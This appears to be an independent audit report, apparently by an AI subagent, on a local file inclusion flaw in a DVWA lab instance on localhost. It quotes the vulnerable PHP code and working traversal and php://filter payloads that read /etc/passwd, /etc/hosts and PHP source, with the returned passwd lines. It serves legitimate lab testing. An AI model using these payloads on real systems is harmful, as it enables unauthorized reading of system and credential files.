# H6 Independent Audit — File Inclusion at `/vulnerabilities/fi/`

**Hypothesis:** The `page` parameter at `vulnerabilities/fi/` is used to include a local or remote file without validation, enabling file inclusion.  
**Class:** file-inclusion  
**Location:** `vulnerabilities/fi/`  
**Auditor method:** independent-subagent (raw HTTP; no verifier evidence consulted)  
**Date:** 2026-08-02  
**Target:** http://localhost:4280 (security level = `low`)

## Setup (independent)

1. `GET /login.php`, extract CSRF `user_token`, `POST` `admin` / `password` → landed on `/index.php` (authenticated).
2. `POST /security.php` with `security=low` → confirmed "Security level is currently: **low**".
3. Session cookies: `PHPSESSID=…`, `security=low`. All FI requests used this session.

## Success criteria (auditor-defined)

Finding is real only if the untrusted `page` query value causes the server to include and return contents of a file **outside** the intended `file1.php` / `file2.php` / `file3.php` / `include.php` set — specifically, clear host OS file contents (e.g. `/etc/passwd` markers `root:x:0:0`) appearing in the HTTP response body.

## Source observation (read-only clone, independent)

At security `low`, `vulnerabilities/fi/source/low.php` assigns the GET parameter with no validation:

```php
$file = $_GET[ 'page' ];
```

`vulnerabilities/fi/index.php` then includes it unconditionally:

```php
if( isset( $file ) )
	include( $file );
```

No path checks, allowlist, or `basename` filtering on the low level.

## Tests executed

### Control — intended include

```
GET /vulnerabilities/fi/?page=file1.php
```

- HTTP 200, normal DVWA File Inclusion page (no OS file contents). Expected baseline.

### LFI — path traversal to `/etc/passwd` (primary)

```
GET /vulnerabilities/fi/?page=../../../../../../etc/passwd
Cookie: PHPSESSID=…; security=low
```

- HTTP 200, `Content-Type: text/html;charset=utf-8`, body length ~4219
- Response body contained full `/etc/passwd` entries, including:

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
…
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
mysql:x:101:101:MySQL Server,,,:/nonexistent:/bin/false
```

**Success criterion met:** host OS account file contents are reflected via the include.

Same markers also returned for:

- `?page=../../../../../etc/passwd` (5-level traversal)
- `?page=/etc/passwd` (absolute path)
- `?page=file:///etc/passwd` (`file://` wrapper)

### LFI — secondary file (`/etc/hosts`)

```
GET /vulnerabilities/fi/?page=../../../../../../etc/hosts
```

- HTTP 200; body contained `127.0.0.1 localhost` and Docker-bridge style hosts entries. Confirms arbitrary local-file read, not a one-off `/etc/passwd` quirk.

### PHP filter wrapper (source disclosure)

```
GET /vulnerabilities/fi/?page=php://filter/convert.base64-encode/resource=file1.php
```

- HTTP 200; body contained base64 blob starting `PD9waHA` (`<?php` in base64). Confirms stream wrappers are accepted by the same unsanitized `include`.

### Negative / non-reproducing variants (for completeness)

- `?page=../../../../etc/passwd` (only 4 levels from this path) did **not** surface passwd markers in this environment (depth insufficient or path resolution differs) — deeper traversal and absolute path still succeed.
- Null-byte termination (`%00`) did not help here (modern PHP).

## Verdict

**audited-confirmed.** Independently reproduced Local File Inclusion: the `page` parameter is passed straight into PHP `include()` with no validation at security=low, and live requests return `/etc/passwd`, `/etc/hosts`, and PHP source via filter wrappers. Hypothesis statement holds for local file inclusion; remote inclusion was not required to confirm the class and was not the focus of this audit (RFI depends on `allow_url_include`).
